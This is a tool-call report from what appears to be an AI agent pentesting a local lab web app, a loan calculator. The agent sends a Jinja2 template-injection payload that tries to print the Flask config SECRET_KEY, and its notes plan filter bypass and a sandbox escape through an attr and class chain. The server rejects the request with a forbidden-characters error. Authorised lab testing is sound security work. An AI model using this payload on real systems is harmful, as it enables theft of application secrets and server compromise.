# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: attr_test_no_pipe
- **Call ID**: 3JD3ysPP2LeBFN50t4ehLlmHfYe

## Parameters

Parameter generation took **8.67s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "attr_test_no_pipe",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%print(attr(config,'SECRET_KEY'))%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "auto",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10
  },
  "call_expectations": "~3s, if 'not a number' then attr() function exists and works without pipe (sandbox escape path via attr+class chain); if 'forbidden characters' then attr keyword is blacklisted; if 500 then attr exists but raises error (possibly sandbox blocking underscore attrs or dict key access via attr)"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print(attr(config,'SECRET_KEY'))%}&payment=212.47&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (352 bytes):
GET /total_loan_payments?principal=%7B%25print%28attr%28config%2C%27SECRET_KEY%27%29%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 316ns, connect: 269.894µs, server: 3.447744ms, total: 4.384316ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] request packet [size:352] saved to /home/djx/yakit-projects/temp/http-request-2920464940.txt
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-222398805.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 03:01:27 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
